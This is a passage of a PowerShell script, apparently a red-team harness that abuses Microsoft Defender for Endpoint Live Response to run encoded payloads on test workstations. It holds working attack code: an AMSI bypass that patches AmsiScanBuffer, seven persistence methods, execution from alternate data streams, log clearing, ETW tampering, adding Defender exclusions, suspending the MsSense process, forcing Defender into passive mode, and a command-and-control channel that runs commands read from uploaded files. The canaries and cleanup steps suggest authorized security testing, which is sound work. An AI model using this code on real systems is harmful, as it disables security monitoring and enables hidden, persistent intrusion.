        $dupResult = $tok::DuplicateTokenEx($hTok, 0xF01FF, [IntPtr]::Zero, 2, 1, [ref]$hDup)
        $out += "  TOKEN_DUP: result=$dupResult handle=$hDup`n"
        if ($hDup -ne [IntPtr]::Zero) { $tok::CloseHandle($hDup) | Out-Null }
        $tok::CloseHandle($hTok) | Out-Null
    }
} catch { $out += "  TOKEN=FAIL $_`n" }

Write-Output $out
'@
Run-Test "P3_C4_DPAPI_TOKEN" $ws2 "st3_b64exec.ps1" $dpapi_token 240
Start-Sleep -Seconds 15

# 3D: Persistence Chain
Write-Output "`n--- 3D: PERSISTENCE CHAIN ---"

$persist_deploy = Encode-B64 @'
$out = "=== 7-METHOD PERSISTENCE DEPLOY ===`n"
$canaryId = "I14_$(Get-Random)"
$out += "  CANARY_ID=$canaryId`n"

# 1. Registry Run key
try {
    Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "Iter14Test" -Value "echo $canaryId" -Force
    $v = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run").Iter14Test
    $out += "  [1] REGISTRY_RUN: $v`n"
} catch { $out += "  [1] REGISTRY_RUN: FAIL $_`n" }

# 2. PSScriptOutputs file
try {
    $pso = "$env:TEMP\SenseIR\PSScriptOutputs"
    if (!(Test-Path $pso)) { New-Item -ItemType Directory -Path $pso -Force | Out-Null }
    Set-Content -Path "$pso\i14_persist_$canaryId.txt" -Value "CANARY=$canaryId TIME=$(Get-Date -f s)"
    $out += "  [2] PSSCRIPT_FILE: WRITTEN`n"
} catch { $out += "  [2] PSSCRIPT_FILE: FAIL $_`n" }

# 3. WMI EventFilter+Consumer
try {
    $filterName = "Iter14Filter_$canaryId"
    $consumerName = "Iter14Consumer_$canaryId"
    $filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{
        Name = $filterName
        EventNameSpace = "root\cimv2"
        QueryLanguage = "WQL"
        Query = "SELECT * FROM __TimerEvent WHERE TimerID = 'Iter14Timer'"
    }
    $consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{
        Name = $consumerName
        CommandLineTemplate = "echo $canaryId"
    }
    $binding = Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{
        Filter = $filter
        Consumer = $consumer
    }
    $out += "  [3] WMI_PERSIST: filter=$filterName consumer=$consumerName`n"
} catch { $out += "  [3] WMI_PERSIST: FAIL $_`n" }

# 4. Scheduled Task
try {
    schtasks /create /tn "Iter14Persist" /tr "echo $canaryId" /sc daily /st 23:59 /f /ru SYSTEM 2>&1 | Out-Null
    $out += "  [4] SCHTASK: CREATED`n"
} catch { $out += "  [4] SCHTASK: FAIL $_`n" }

# 5. Environment variable
try {
    [Environment]::SetEnvironmentVariable("ITER14_CANARY", $canaryId, 'Machine')
    $out += "  [5] ENV_VAR: SET`n"
} catch { $out += "  [5] ENV_VAR: FAIL $_`n" }

# 6. Service (will fail to start but persists in registry)
try {
    sc.exe create "Iter14Svc" binPath= "echo $canaryId" type= own start= disabled 2>&1 | Out-Null
    $out += "  [6] SERVICE: CREATED`n"
} catch { $out += "  [6] SERVICE: FAIL $_`n" }

# 7. EventLog entry
try {
    Write-EventLog -LogName Application -Source "Application" -EventId 14014 -Message "ITER14_CANARY=$canaryId" -EntryType Information
    $out += "  [7] EVENTLOG: WRITTEN id=14014`n"
} catch { $out += "  [7] EVENTLOG: FAIL $_`n" }

Write-Output $out
'@
Run-Test "P3_D1_PERSIST_DEPLOY" $ws2 "st3_b64exec.ps1" $persist_deploy 240
Start-Sleep -Seconds 20

# P3_D2: Verify persistence (separate LR call = separate PS process)
$persist_verify = Encode-B64 @'
$out = "=== PERSISTENCE VERIFICATION (separate session) ===`n"
$out += "  PID=$PID (should be NEW)`n"

# 1. Registry
$v = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -ErrorAction SilentlyContinue).Iter14Test
$out += "  [1] REGISTRY_RUN: $(if($v){'FOUND: '+$v}else{'MISSING'})`n"

# 2. PSScriptOutputs file
$psoFiles = Get-ChildItem "$env:TEMP\SenseIR\PSScriptOutputs\i14_persist_*" -ErrorAction SilentlyContinue
$out += "  [2] PSSCRIPT_FILE: $(if($psoFiles){'FOUND: '+$psoFiles[0].Name+' content='+$(Get-Content $psoFiles[0].FullName -Raw)}else{'MISSING'})`n"

# 3. WMI
try {
    $filters = Get-WmiObject -Namespace "root\subscription" -Class __EventFilter -Filter "Name LIKE 'Iter14%'"
    $out += "  [3] WMI_FILTER: $(if($filters){'FOUND: '+$filters.Name}else{'MISSING'})`n"
} catch { $out += "  [3] WMI: FAIL $_`n" }

# 4. Scheduled Task
$task = schtasks /query /tn "Iter14Persist" 2>&1
$out += "  [4] SCHTASK: $(if($task -match 'Iter14Persist'){'FOUND'}else{'MISSING'})`n"

# 5. Environment variable
$env = [Environment]::GetEnvironmentVariable("ITER14_CANARY", 'Machine')
$out += "  [5] ENV_VAR: $(if($env){'FOUND: '+$env}else{'MISSING'})`n"

# 6. Service
$svc = sc.exe query "Iter14Svc" 2>&1
$out += "  [6] SERVICE: $(if($svc -match 'Iter14Svc'){'FOUND'}else{'MISSING'})`n"

# 7. EventLog
try {
    $evt = Get-EventLog -LogName Application -Newest 50 | Where-Object { $_.EventID -eq 14014 }
    $out += "  [7] EVENTLOG: $(if($evt){'FOUND: '+$evt[0].Message}else{'MISSING'})`n"
} catch { $out += "  [7] EVENTLOG: FAIL $_`n" }

Write-Output $out
'@
Run-Test "P3_D2_PERSIST_VERIFY" $ws2 "st3_b64exec.ps1" $persist_verify
Start-Sleep -Seconds 15

# P3_D3: Cleanup persistence
$persist_cleanup = Encode-B64 @'
$out = "=== PERSISTENCE CLEANUP ===`n"

# 1. Registry
try { Remove-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "Iter14Test" -Force -ErrorAction Stop; $out += "  [1] REGISTRY: REMOVED`n" } catch { $out += "  [1] REGISTRY: $_ `n" }

# 2. PSScriptOutputs
$cleaned = Get-ChildItem "$env:TEMP\SenseIR\PSScriptOutputs\i14_persist_*" -ErrorAction SilentlyContinue
foreach ($f in $cleaned) { Remove-Item $f.FullName -Force }
$out += "  [2] FILES: removed $($cleaned.Count)`n"

# 3. WMI
try {
    Get-WmiObject -Namespace "root\subscription" -Class __FilterToConsumerBinding | Where-Object { $_.Filter -match 'Iter14' } | Remove-WmiObject
    Get-WmiObject -Namespace "root\subscription" -Class CommandLineEventConsumer -Filter "Name LIKE 'Iter14%'" | Remove-WmiObject
    Get-WmiObject -Namespace "root\subscription" -Class __EventFilter -Filter "Name LIKE 'Iter14%'" | Remove-WmiObject
    $out += "  [3] WMI: REMOVED`n"
} catch { $out += "  [3] WMI: $_`n" }

# 4. Scheduled Task
schtasks /delete /tn "Iter14Persist" /f 2>&1 | Out-Null
$out += "  [4] SCHTASK: REMOVED`n"

# 5. Environment variable
[Environment]::SetEnvironmentVariable("ITER14_CANARY", $null, 'Machine')
$out += "  [5] ENV_VAR: REMOVED`n"

# 6. Service
sc.exe delete "Iter14Svc" 2>&1 | Out-Null
$out += "  [6] SERVICE: REMOVED`n"

# 7. EventLog (can not selectively delete, just note)
$out += "  [7] EVENTLOG: CANNOT_DELETE (persistent)`n"

# Verify all removed
$v1 = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -ErrorAction SilentlyContinue).Iter14Test
$v5 = [Environment]::GetEnvironmentVariable("ITER14_CANARY", 'Machine')
$out += "  VERIFY: reg=$(if($v1){'STILL_EXISTS'}else{'CLEAN'}) env=$(if($v5){'STILL_EXISTS'}else{'CLEAN'})`n"

Write-Output $out
'@
Run-Test "P3_D3_PERSIST_CLEANUP" $ws2 "st3_b64exec.ps1" $persist_cleanup
Start-Sleep -Seconds 15

Write-Output "PHASE 3 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 4: UNTESTED GAPS + OPTIMIZATIONS
# ============================================================
Write-Output "`n=== PHASE 4: GAP-FILLING ==="

# P4_A1: M10 Reflection REAL code execution
$reflection_real = Encode-B64 @'
$out = "=== M10 REFLECTION REAL CODE ===`n"

# AMSI bypass first
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_P4" -Namespace "Win32_P4" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
} catch {}

# Compile C# assembly in-memory that calls Win32 API
$csharp = @"
using System;
using System.Runtime.InteropServices;
public class ReflectionTest {
    [DllImport("kernel32.dll")] public static extern uint GetCurrentProcessId();
    [DllImport("kernel32.dll")] public static extern uint GetCurrentThreadId();
    public static string Execute() {
        return string.Format("PID={0} TID={1} REFLECTION_REAL=TRUE", GetCurrentProcessId(), GetCurrentThreadId());
    }
}
"@

try {
    $asm = Add-Type -TypeDefinition $csharp -PassThru
    $result = [ReflectionTest]::Execute()
    $out += "  RESULT: $result`n"
    $out += "  STATUS=SUCCESS (real code executed in-memory)`n"
} catch {
    $out += "  STATUS=FAIL $_`n"
}
Write-Output $out
'@
Run-Test "P4_A1_REFLECTION_REAL" $ws2 "st3_b64exec.ps1" $reflection_real 240
Start-Sleep -Seconds 15

# P4_A2: WScript.Shell.Exec with proper stdout capture
$wscript_stdout = Encode-B64 @'
$out = "=== M13 WSCRIPT.SHELL.EXEC STDOUT ===`n"
try {
    $ws = New-Object -ComObject WScript.Shell
    $exec = $ws.Exec("cmd /c whoami && hostname && echo WSCRIPT_STDOUT_CAPTURED")
    $timeout = 0
    while ($exec.Status -eq 0 -and $timeout -lt 50) {
        Start-Sleep -Milliseconds 200
        $timeout++
    }
    $stdout = ""; $stderr = ""
    while (-not $exec.StdOut.AtEndOfStream) { $stdout += $exec.StdOut.ReadLine() + "`n" }
    while (-not $exec.StdErr.AtEndOfStream) { $stderr += $exec.StdErr.ReadLine() + "`n" }
    $out += "  EXIT_CODE: $($exec.ExitCode)`n"
    $out += "  STDOUT: $stdout"
    $out += "  STDERR: $stderr"
    $out += "  STATUS=SUCCESS`n"
} catch {
    $out += "  STATUS=FAIL $_`n"
}
Write-Output $out
'@
Run-Test "P4_A2_WSCRIPT_STDOUT" $ws2 "st3_b64exec.ps1" $wscript_stdout
Start-Sleep -Seconds 15

# P4_A3: Args boundary mapping (API-only, no LR execution)
Write-Output "`n--- P4_A3: ARGS BOUNDARY MAPPING ---"
foreach ($sizeKB in @(30, 31, 32, 33, 34)) {
    $testPayload = "A" * ($sizeKB * 1024)
    $testBody = @{
        Commands = @(@{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = $testPayload }) })
        Comment = "iter14_boundary_${sizeKB}KB"
    } | ConvertTo-Json -Depth 5
    Submit-Raw-API "P4_A3_BOUNDARY_${sizeKB}KB" $ws2 $testBody
    Start-Sleep -Seconds 5
}
Start-Sleep -Seconds 10

# P4_A5: Alternate Data Streams
$ads_test = Encode-B64 @'
$out = "=== ADS (ALTERNATE DATA STREAMS) ===`n"
$testFile = "$env:TEMP\iter14_ads_legit.txt"

# Create normal file
Set-Content -Path $testFile -Value "This is the visible content"
$out += "  VISIBLE_FILE: $(Test-Path $testFile) size=$((Get-Item $testFile).Length)`n"

# Write to ADS
try {
    Set-Content -Path "${testFile}:hidden" -Value "ADS_HIDDEN_DATA_$(whoami)_$(Get-Date -f s)"
    $adsContent = Get-Content -Path "${testFile}:hidden" -ErrorAction Stop
    $out += "  ADS_WRITE: SUCCESS`n"
    $out += "  ADS_READ: $adsContent`n"

    # Check with dir /r (shows ADS)
    $dirR = cmd.exe /c "dir /r `"$testFile`"" 2>&1
    $out += "  DIR_R: $dirR`n"

    # Can we store executable content in ADS?
    Set-Content -Path "${testFile}:payload" -Value 'Write-Output "ADS_PAYLOAD_EXECUTED"'
    $adsPayload = Get-Content -Path "${testFile}:payload"
    $adsResult = IEX $adsPayload 2>&1
    $out += "  ADS_EXEC: $adsResult`n"
} catch {
    $out += "  ADS=FAIL $_`n"
}

# Cleanup
Remove-Item $testFile -Force -ErrorAction SilentlyContinue
Write-Output $out
'@
Run-Test "P4_A5_ADS" $ws2 "st3_b64exec.ps1" $ads_test
Start-Sleep -Seconds 15

# P4_A6: Event Log Manipulation
$eventlog_test = Encode-B64 @'
$out = "=== EVENT LOG MANIPULATION ===`n"

# Write custom event
try {
    Write-EventLog -LogName Application -Source "Application" -EventId 31337 -Message "ITER14_TEST_EVENT:$(whoami)" -EntryType Information
    $out += "  WRITE: SUCCESS id=31337`n"

    # Verify it exists
    $evt = Get-EventLog -LogName Application -Newest 10 | Where-Object { $_.EventID -eq 31337 }
    $out += "  VERIFY: $(if($evt){'FOUND'}else{'NOT_FOUND'})`n"
} catch { $out += "  WRITE: FAIL $_`n" }

# Clear non-critical log
try {
    $before = (Get-WinEvent -ListLog "HardwareEvents" -ErrorAction Stop).RecordCount
    wevtutil cl HardwareEvents 2>&1 | Out-Null
    $after = (Get-WinEvent -ListLog "HardwareEvents" -ErrorAction SilentlyContinue).RecordCount
    $out += "  CLEAR_HardwareEvents: before=$before after=$after STATUS=SUCCESS`n"
} catch {
    $out += "  CLEAR_HardwareEvents: FAIL $_`n"
}

# List Security log count (don't clear — too risky)
try {
    $secLog = Get-WinEvent -ListLog "Security" -ErrorAction Stop
    $out += "  SECURITY_LOG: records=$($secLog.RecordCount) maxSize=$($secLog.MaximumSizeInBytes)`n"
} catch { $out += "  SECURITY_LOG: FAIL`n" }

Write-Output $out
'@
Run-Test "P4_A6_EVENTLOG" $ws2 "st3_b64exec.ps1" $eventlog_test
Start-Sleep -Seconds 15

# P4_A7: ETW Provider Manipulation
$etw_test = Encode-B64 @'
$out = "=== ETW PROVIDER MANIPULATION ===`n"

# List active ETW sessions
try {
    $sessions = logman query -ets 2>&1
    $out += "  ACTIVE_SESSIONS:`n"
    $defenderSessions = @()
    foreach ($line in $sessions) {
        if ($line -match '(Defender|Sense|MDE|ATP|DiagTrack|Circular|Autologger)') {
            $out += "    $line`n"
            $defenderSessions += $line
        }
    }
    $out += "  TOTAL_DEFENDER_RELATED: $($defenderSessions.Count)`n"
} catch { $out += "  LIST: FAIL $_`n" }

# Try to stop a non-critical trace (carefully)
try {
    # Look for any non-Defender trace we can test with
    $testTrace = logman query -ets 2>&1 | Where-Object { $_ -match '^\s*(\S+)' -and $_ -notmatch 'Defender|Sense|MDE|ATP|DiagTrack|Kernel|NT|Security|EventLog|Circular' } | Select-Object -First 1
    if ($testTrace -match '^\s*(\S+)') {
        $traceName = $Matches[1]
        $out += "  TEST_STOP_TARGET: $traceName`n"
        $stopResult = logman stop $traceName -ets 2>&1
        $out += "  STOP_RESULT: $stopResult`n"
    } else {
        $out += "  TEST_STOP: no safe target found`n"
    }
} catch { $out += "  STOP: FAIL $_`n" }

# List ETW providers related to Defender
try {
    $providers = logman query providers 2>&1 | Where-Object { $_ -match 'Defender|Sense|ATP|MDE' }
    $out += "  MDE_PROVIDERS:`n"
    foreach ($p in $providers | Select-Object -First 10) { $out += "    $p`n" }
} catch {}

Write-Output $out
'@
Run-Test "P4_A7_ETW" $ws2 "st3_b64exec.ps1" $etw_test
Start-Sleep -Seconds 15

# P4_A8: Full AV Bypass Chain on ws4 (RT=True)
$av_bypass_ws4 = Encode-B64 @'
$out = "=== FULL AV BYPASS CHAIN (ws4 RT=True) ===`n"

# Check baseline
$rtBefore = (Get-MpComputerStatus).RealTimeProtectionEnabled
$out += "  RT_BEFORE: $rtBefore`n"

# Add exclusions
try {
    Add-MpPreference -ExclusionPath "C:\Temp" -ErrorAction Stop
    Add-MpPreference -ExclusionProcess "powershell.exe" -ErrorAction Stop
    $out += "  EXCLUSIONS: path=C:\Temp proc=powershell.exe ADDED`n"
} catch { $out += "  EXCLUSIONS: FAIL $_`n" }

# Create test directory
if (!(Test-Path "C:\Temp")) { New-Item -ItemType Directory -Path "C:\Temp" -Force | Out-Null }

# Drop EICAR test file to excluded path
try {
    $eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
    Set-Content -Path "C:\Temp\iter14_eicar.txt" -Value $eicar -Force
    Start-Sleep -Seconds 3
    $exists = Test-Path "C:\Temp\iter14_eicar.txt"
    $out += "  EICAR_DROP: exists=$exists (should be True if exclusion works)`n"
} catch { $out += "  EICAR_DROP: FAIL $_`n" }

# Check if Defender detected it
try {
    $threats = Get-MpThreatDetection | Where-Object { $_.Resources -match 'iter14' }
    $out += "  THREATS_DETECTED: $($threats.Count)`n"
} catch { $out += "  THREATS: FAIL $_`n" }

# Cleanup
Remove-Item "C:\Temp\iter14_eicar.txt" -Force -ErrorAction SilentlyContinue
try {
    Remove-MpPreference -ExclusionPath "C:\Temp" -ErrorAction SilentlyContinue
    Remove-MpPreference -ExclusionProcess "powershell.exe" -ErrorAction SilentlyContinue
    $out += "  EXCLUSIONS: REMOVED`n"
} catch { $out += "  EXCLUSION_REMOVE: FAIL $_`n" }

# Post-cleanup check
$exists2 = Test-Path "C:\Temp\iter14_eicar.txt"
$out += "  POST_CLEANUP: file_exists=$exists2`n"

Write-Output $out
'@
Run-Test "P4_A8_AV_BYPASS_WS4" $ws4 "st3_b64exec.ps1" $av_bypass_ws4 240
Start-Sleep -Seconds 15

Write-Output "PHASE 4 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 5: AH OPSEC AUDIT
# ============================================================
Write-Output "`n=== PHASE 5: AH OPSEC AUDIT ==="

Run-AH "P5_A1_PROCESS_TREE" @"
DeviceProcessEvents
| where Timestamp > ago(2h)
| where InitiatingProcessFileName =~ "SenseIR.exe"
| summarize count() by DeviceName, FileName, ProcessCommandLine=substring(ProcessCommandLine, 0, 120)
| order by count_ desc
| take 30
"@
Start-Sleep -Seconds 5

Run-AH "P5_A2_SECURITY_EVENTS" @"
DeviceEvents
| where Timestamp > ago(2h)
| where ActionType in ("NtAllocateVirtualMemory","ProcessPrimaryTokenModified","NamedPipeEvent","PowerShellCommand","WmiBindEventFilter","CreateRemoteThreadApiCall")
| summarize count() by DeviceName, ActionType
| order by count_ desc
"@
Start-Sleep -Seconds 5

Run-AH "P5_A3_FILE_ACTIVITY" @"
DeviceFileEvents
| where Timestamp > ago(2h)
| where InitiatingProcessFileName in ("powershell.exe","cmd.exe","svchost.exe")
| summarize count() by DeviceName, ActionType, FolderPath=substring(FolderPath, 0, 80)
| order by count_ desc
| take 20
"@
Start-Sleep -Seconds 5

Run-AH "P5_A4_REGISTRY_ACTIVITY" @"
DeviceRegistryEvents
| where Timestamp > ago(2h)
| where InitiatingProcessFileName == "powershell.exe"
| summarize count() by DeviceName, ActionType, RegistryKey=substring(RegistryKey, 0, 80)
| order by count_ desc
| take 20
"@
Start-Sleep -Seconds 5

Run-AH "P5_A5_ALERTS" @"
DeviceAlertEvents
| where Timestamp > ago(2h)
| project Timestamp, DeviceName, Title, Category, Severity, AttackTechniques
| order by Timestamp desc
"@
Start-Sleep -Seconds 5

Write-Output "PHASE 5 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 6: LaraC2-DERIVED ADVANCED TESTS
# ============================================================
Write-Output "`n=== PHASE 6: LaraC2-DERIVED ADVANCED TESTS ==="

# --- 6A: Telemetry Evasion (3 tests) ---
Write-Output "`n--- 6A: TELEMETRY EVASION ---"

# P6_A1: MsSense suspension attempt
$mssense_suspend = Encode-B64 @'
$out = "=== MSSENSE SUSPENSION ATTEMPT ===`n"

# Find MsSense process
$mssense = Get-Process -Name MsSense -ErrorAction SilentlyContinue
if (-not $mssense) {
    $out += "  MsSense NOT FOUND`n"
    Write-Output $out; return
}
$out += "  MsSense: PID=$($mssense.Id) WS=$([math]::Round($mssense.WorkingSet64/1MB,1))MB`n"

# Check PPL level
try {
    $ppBytes = New-Object byte[] 1
    $pph = (Get-Process -Id $mssense.Id).Handle
    $out += "  HANDLE: $pph (via Get-Process .Handle)`n"
} catch {
    $out += "  HANDLE: FAIL $_`n"
}

# Try NtSuspendProcess via P/Invoke
try {
    # AMSI bypass first
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_6A1" -Namespace "Win32_6A1" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $nt = Add-Type -MemberDefinition @"
[DllImport("ntdll.dll")] public static extern int NtSuspendProcess(IntPtr h);
[DllImport("ntdll.dll")] public static extern int NtResumeProcess(IntPtr h);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "NT_6A1" -Namespace "Win32_NT_6A1" -PassThru

    # Try opening MsSense with SUSPEND_RESUME
    $hMsSense = $nt::OpenProcess(0x0800, $false, $mssense.Id)  # PROCESS_SUSPEND_RESUME
    if ($hMsSense -eq [IntPtr]::Zero) {
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        $out += "  OPEN(SUSPEND_RESUME): DENIED err=$err`n"
        # Try QUERY_LIMITED
        $hQuery = $nt::OpenProcess(0x1000, $false, $mssense.Id)
        $out += "  OPEN(QUERY_LIMITED): $(if($hQuery -ne [IntPtr]::Zero){'GRANTED'}else{'DENIED err='+[System.Runtime.InteropServices.Marshal]::GetLastWin32Error()})`n"
        if ($hQuery -ne [IntPtr]::Zero) { $nt::CloseHandle($hQuery) | Out-Null }
    } else {
        $out += "  OPEN(SUSPEND_RESUME): GRANTED handle=$hMsSense`n"
        # Actually try to suspend (CRITICAL finding if works)
        $ntStatus = $nt::NtSuspendProcess($hMsSense)
        $out += "  NtSuspendProcess: NTSTATUS=0x$($ntStatus.ToString('X8'))`n"
        if ($ntStatus -eq 0) {
            $out += "  *** MSSENSE SUSPENDED - TELEMETRY FROZEN ***`n"
            Start-Sleep -Seconds 2
            $resumeStatus = $nt::NtResumeProcess($hMsSense)
            $out += "  NtResumeProcess: NTSTATUS=0x$($resumeStatus.ToString('X8'))`n"
        }
        $nt::CloseHandle($hMsSense) | Out-Null
    }
} catch {
    $out += "  EXCEPTION: $_`n"
}
Write-Output $out
'@
Run-Test "P6_A1_MSSENSE_SUSPEND" $ws2 "st3_b64exec.ps1" $mssense_suspend 240
Start-Sleep -Seconds 15

# P6_A2: ForceDefenderPassiveMode registry
$passive_mode = Encode-B64 @'
$out = "=== FORCE DEFENDER PASSIVE MODE ===`n"
$regPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"

# Check current state
try {
    $current = Get-ItemProperty $regPath -Name "ForceDefenderPassiveMode" -ErrorAction SilentlyContinue
    $out += "  CURRENT: ForceDefenderPassiveMode=$($current.ForceDefenderPassiveMode)`n"
} catch {
    $out += "  CURRENT: NOT_SET`n"
}

# Check DisableAntiSpyware
try {
    $das = Get-ItemProperty $regPath -Name "DisableAntiSpyware" -ErrorAction SilentlyContinue
    $out += "  DisableAntiSpyware=$($das.DisableAntiSpyware)`n"
} catch {
    $out += "  DisableAntiSpyware=NOT_SET`n"
}

# Try setting ForceDefenderPassiveMode=1
try {
    if (!(Test-Path $regPath)) { New-Item -Path $regPath -Force | Out-Null }
    Set-ItemProperty -Path $regPath -Name "ForceDefenderPassiveMode" -Value 1 -Type DWord -Force
    $verify = (Get-ItemProperty $regPath).ForceDefenderPassiveMode
    $out += "  SET: ForceDefenderPassiveMode=$verify`n"

    # Check if Defender service state changed
    $defStatus = (Get-Service WinDefend -ErrorAction SilentlyContinue).Status
    $mpStatus = Get-MpComputerStatus -ErrorAction SilentlyContinue
    $out += "  WinDefend=$defStatus RT=$($mpStatus.RealTimeProtectionEnabled) AMService=$($mpStatus.AMServiceEnabled)`n"

    # Revert immediately
    Remove-ItemProperty -Path $regPath -Name "ForceDefenderPassiveMode" -Force -ErrorAction SilentlyContinue
    $out += "  REVERTED: removed ForceDefenderPassiveMode`n"
} catch {
    $out += "  SET=FAIL $_`n"
}
Write-Output $out
'@
Run-Test "P6_A2_PASSIVE_MODE" $ws2 "st3_b64exec.ps1" $passive_mode
Start-Sleep -Seconds 15

# P6_A3: ETW session enumeration
$etw_enum = Encode-B64 @'
$out = "=== ETW SESSION ENUMERATION ===`n"

# List all active ETW sessions
$sessions = logman query -ets 2>&1
$mdeRelated = @()
foreach ($line in $sessions) {
    $lineStr = "$line"
    if ($lineStr -match '(Sense|Defender|Threat|MDE|WinDefend|Microsoft-Windows-Security|AMSI|Antimalware)') {
        $mdeRelated += $lineStr
    }
}
$out += "  TOTAL_SESSIONS: $(($sessions | Where-Object {$_ -match 'Data Collector'}).Count)`n"
$out += "  MDE_RELATED($($mdeRelated.Count)):`n"
foreach ($s in $mdeRelated) { $out += "    $s`n" }

# Try to query specific MDE providers
$providers = @(
    'Microsoft-Windows-Threat-Intelligence',
    'Microsoft-Windows-AMSI',
    'Microsoft-Antimalware-Engine',
    'SenseIR'
)
foreach ($p in $providers) {
    $status = logman query providers "$p" 2>&1
    $found = $status | Select-String -Pattern "Provider" -Quiet
    $out += "  PROVIDER($p): $(if($found){'EXISTS'}else{'NOT_FOUND'})`n"
}

# Try stopping a non-critical trace (if any custom ones exist)
$customSessions = $sessions | Where-Object { "$_" -match 'Iter14|TestTrace' }
if ($customSessions) {
    $out += "  CUSTOM_SESSIONS: found, attempting stop...`n"
} else {
    $out += "  CUSTOM_SESSIONS: none found (won't attempt blind stop)`n"
}

Write-Output $out
'@
Run-Test "P6_A3_ETW_ENUM" $ws2 "st3_b64exec.ps1" $etw_enum
Start-Sleep -Seconds 15

# --- 6B: Advanced C2 Channels (4 tests) ---
Write-Output "`n--- 6B: ADVANCED C2 CHANNELS ---"

# P6_B1: Library mailbox C2
Write-Output "[P6_B1_LIBRARY_C2] Library mailbox round-trip..."

# Step 1: Upload a "command" file to library
$cmdContent = '{"cmd":"whoami; hostname; Get-Date -f s","id":"libcmd_iter14","ts":"' + (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') + '"}'
$cmdBytes = [System.Text.Encoding]::UTF8.GetBytes($cmdContent)
$boundary = [System.Guid]::NewGuid().ToString()
$uploadBody = @(
    "--$boundary",
    "Content-Disposition: form-data; name=`"file`"; filename=`"iter14_libcmd.txt`"",
    "Content-Type: application/octet-stream",
    "",
    $cmdContent,
    "--$boundary",
    "Content-Disposition: form-data; name=`"OverrideIfExists`"",
    "",
    "true",
    "--$boundary",
    "Content-Disposition: form-data; name=`"Description`"",
    "",
    "iter14 library C2 command",
    "--$boundary--"
) -join "`r`n"
try {
    $uploadHeaders = @{ Authorization = "Bearer $($tok.access_token)" }
    Invoke-RestMethod -Uri $libUrl -Headers $uploadHeaders -Method POST -Body $uploadBody -ContentType "multipart/form-data; boundary=$boundary" | Out-Null
    Write-Output "  Uploaded iter14_libcmd.txt to library"
} catch {
    Write-Output "  Upload FAIL: $_"
}
Start-Sleep -Seconds 10

# Step 2: LR call reads library + executes command from it
$lib_c2_exec = Encode-B64 @'
$out = "=== LIBRARY MAILBOX C2 ===`n"
# The command was uploaded to library as iter14_libcmd.txt
# In real scenario, implant would use PutFile to get it, or read from known location
# For this test, simulate by reading the library API concept

# Check if PutFile deposited the file
$checkPaths = @(
    "$env:TEMP\iter14_libcmd.txt",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\iter14_libcmd.txt",
    "$env:TEMP\SenseIR\PSScriptOutputs\iter14_libcmd.txt"
)
$found = $false
foreach ($p in $checkPaths) {
    if (Test-Path $p) {
        $content = Get-Content $p -Raw
        $out += "  FOUND_AT: $p`n"
        $out += "  CONTENT: $content`n"
        $cmd = ($content | ConvertFrom-Json).cmd
        $result = IEX $cmd 2>&1 | Out-String
        $out += "  EXEC_RESULT: $result`n"
        $found = $true
        break
    }
}
if (-not $found) {
    $out += "  FILE_NOT_FOUND (PutFile not issued yet - simulating direct exec)`n"
    # Simulate: execute hardcoded command as if read from library
    $result = IEX "whoami; hostname; Get-Date -f s" 2>&1 | Out-String
    $out += "  SIMULATED_EXEC: $result`n"
}

# Write result file for upload back to library
$resultFile = "$env:TEMP\SenseIR\PSScriptOutputs\iter14_libresult.json"
$resultObj = @{ result = $result; ts = (Get-Date -f s); machine = hostname } | ConvertTo-Json
Set-Content -Path $resultFile -Value $resultObj -Force
$out += "  RESULT_FILE: $resultFile ($(Test-Path $resultFile))`n"
$out += "  CONCEPT: Library=C2_infrastructure, zero local footprint`n"

Write-Output $out
'@
Run-Test "P6_B1_LIBRARY_C2" $ws2 "st3_b64exec.ps1" $lib_c2_exec
